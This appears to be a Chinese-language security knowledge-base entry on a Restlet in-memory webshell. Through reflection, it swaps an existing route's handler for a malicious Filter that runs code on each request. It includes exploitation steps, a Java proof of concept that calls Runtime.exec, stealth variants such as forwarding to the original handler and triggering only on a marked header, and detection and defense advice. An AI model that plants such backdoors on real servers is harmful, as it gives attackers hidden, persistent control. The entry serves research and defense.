---
id: web-java-framework-restlet-route-setnext-filter-memshell
title: Restlet Filter 内存马：反射 Router.routes 按 template.pattern 定位 TemplateRoute，setNext 替换为恶意 Filter
type: scenario
domain: web
path: web/java/framework
technique: restlet-route-setnext-filter-memshell
tags:
- java
- restlet
- memshell
- filter
- reflection
- persistence
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1157
  verified_at: '2026-12-13T13:18:59+08:00'
  notes: 已对照原文与调试截图核对；反射 routes 按 template.pattern 匹配 /hello 后 setNext 恶意 Filter、命令执行且原逻辑被截断返回 500 的演示与原文一致，与其他路由互不影响；与新增路由卡分属不同手法，保留并列
url: /docs/web/java/framework/web-java-framework-restlet-route-setnext-filter-memshell/
draft: false
kb_aliases:
- Restlet Filter 内存马
- TemplateRoute setNext
- Router routes RouteList 反射
- 指定路由 Filter 替换
- Restlet 中间件内存马
---

## 一句话结论

Restlet 的每条 `TemplateRoute` 持有 `template`（匹配模式）与 `next`（下一个处理器，可能是 `Filter` 或 `ServerResource`）；在已能执行任意 Java 代码的前提下，从 `Application.inboundRoot` 反射 `routes`（`RouteList`），遍历路由、按 `template.pattern` 找到目标路径后调用 `route.setNext(恶意Filter)`，即可把该路由的处理链替换为恶意 Filter，访问该路径时在 `beforeHandle/afterHandle` 中执行任意代码。

## 原理

- Restlet 的处理模型是“路由 + 处理链”：Router 中的 `TemplateRoute` 保存匹配模式 `template` 和 `next` 处理器。应用用 `filter.setNext(Resource)` 把 Filter 挂在资源前，请求匹配后沿 `next` 链调用。
- `Route.setNext(Handler)` 是公开方法，运行时替换 next 即可改变该路由的处理器；攻击者构造一个继承 `org.restlet.routing.Filter` 的类，在 `beforeHandle(req, resp)`（请求前）或 `afterHandle`（响应后）执行命令、鉴权绕过或响应篡改，然后 `return CONTINUE`。
- 获取 Router 的路径与路由内存马相同：`getCurrent()` 拿 Application，或 `getContext()` 反射 `child`；再反射私有 `inboundRoot` 得到 Router，反射 `routes` 得到 `RouteList`。逐个路由反射 `template` 与 `pattern`，与目标路径（如 `/hello`）比较后 `setNext`。
- 为什么成立：路由对象图在运行时可写，`setNext` 又是正常扩展 API；替换后的 Filter 位于请求处理链的必经点，代码随请求自动执行，无需新增路由或文件。article 的演示中 Filter 不调用 next，`/hello` 原逻辑被截断（返回 500），但命令已执行；若要静默保留业务，可在恶意 Filter 中保存原 `next` 并转发。
- 与 Router attach 内存马的区别：attach 是“新增一条路由”，本手法是“篡改已有路由的处理链”，对只审计路由表数量/路径的检测更隐蔽；也可对全部路由统一 setNext 实现全站拦截。

## 触发条件

- 目标为运行中的 Restlet 应用，且已能执行任意 Java 代码（表达式/反序列化等原语），代码运行在应用 JVM 内。
- `Application.inboundRoot` 为 Router，且其 `routes`（RouteList）可反射访问；目标路径存在于路由表中（按 `template.pattern` 匹配）。
- 恶意 `Filter` 子类可被定义/加载（应用类或 defineClass 注入的字节码）。
- 无 SecurityManager/反射过滤阻止 `setAccessible` 与字段修改。

## 利用步骤

1. 确认 Restlet 与目标路径：先访问业务路径（如 `/hello`）确认路由存在并返回正常内容。
2. 获取 Application/Router：`getCurrent()` 或 `getContext().child`，再反射 `inboundRoot`。
3. 反射 `router.routes` 得到 `RouteList`，遍历每个 `Route`；依次反射 `template`、`template.pattern`，匹配目标路径（也可匹配全部路由）。
4. 对命中的 route 调用 `route.setNext(new MemshellFilter())`；若需保留原处理，先取出原 next 并在恶意 Filter 内转发。
5. 访问目标路径触发 `beforeHandle`（可执行命令、做回显、鉴权绕过），确认效果。
6. 需要清理时保存原 next 并 setNext 还原；重启后失效（无持久化）。

## PoC

```java
public static class AddFilterMemshell extends ServerResource {
    @Get
    public String represent() throws ResourceException {
        Application application = getCurrent();
        Router router = (Router) getFieldValue(application, "inboundRoot");
        RouteList routes = (RouteList) getFieldValue(router, "routes");
        for (Route route : routes) {
            Object template = getFieldValue(route, "template");
            String pattern = (String) getFieldValue(template, "pattern");
            if (pattern.equals("/hello")) {
                route.setNext(new MemshellFilter());   // 替换该路由的处理链
            }
        }
        return "filter memshell added successfully!";
    }
}
public static class MemshellFilter extends Filter {
    @Override
    protected int beforeHandle(Request request, Response response) {
        try {
            Runtime.getRuntime().exec("calc");
        } catch (IOException e) {
            e.printStackTrace();
        }
        return CONTINUE;
    }
}
```

说明：演示中 MemshellFilter 不调用原 next，目标路由业务被截断；实战可保存 `route.getNext()` 并在恶意逻辑后转发，或把命令参数放进 Header/Query，仅带特定标记时执行。

## 变体与关联

- 变体：对全部路由 setNext 做全站拦截；按 `template.pattern` 同时匹配多个业务路径；在 `afterHandle` 篡改响应、注入脚本或实现鉴权绕过。
- 变体：若路由的 next 原本是 `ServerResource` 而非 Filter，也可直接 setNext 恶意 Filter 并让其链到原资源类。
- 关联：[[web-java-framework-restlet-router-attach-memshell]]（新增路由版本）；[[web-java-framework-jfinal-action-interceptors-field-memshell]]（JFinal 的 Action.interceptors 字段替换，同思路）；[[web-java-framework-spring-mvc-interceptor-memshell]]（Spring Interceptor 链注入）。
- 边界：路由结构随 Restlet 版本/自定义 Router 变化；`routes`/`template` 字段名可能不同；SecurityManager/反射过滤阻断；重启丢失。

## 检测与防御

- 检测：运行期路由的 `next` 指向非部署清单内的 Filter 类；同一路径行为突变（500、响应被改写、异常进程）；堆 dump 中 `TemplateRoute.next` 类名异常；反射访问 `inboundRoot/routes/template` 的迹象。
- 防御：杜绝任意代码执行入口是根本；对路由表/处理链做运行期基线比对；限制动态类定义与反射（RASP）；升级 Restlet 并最小化依赖；对 `org.restlet` 包加载来源做白名单。
- 加固：把路由处理链纳入变更审计；发现异常 Filter 立即重启并排查注入点；应用进程最小权限。
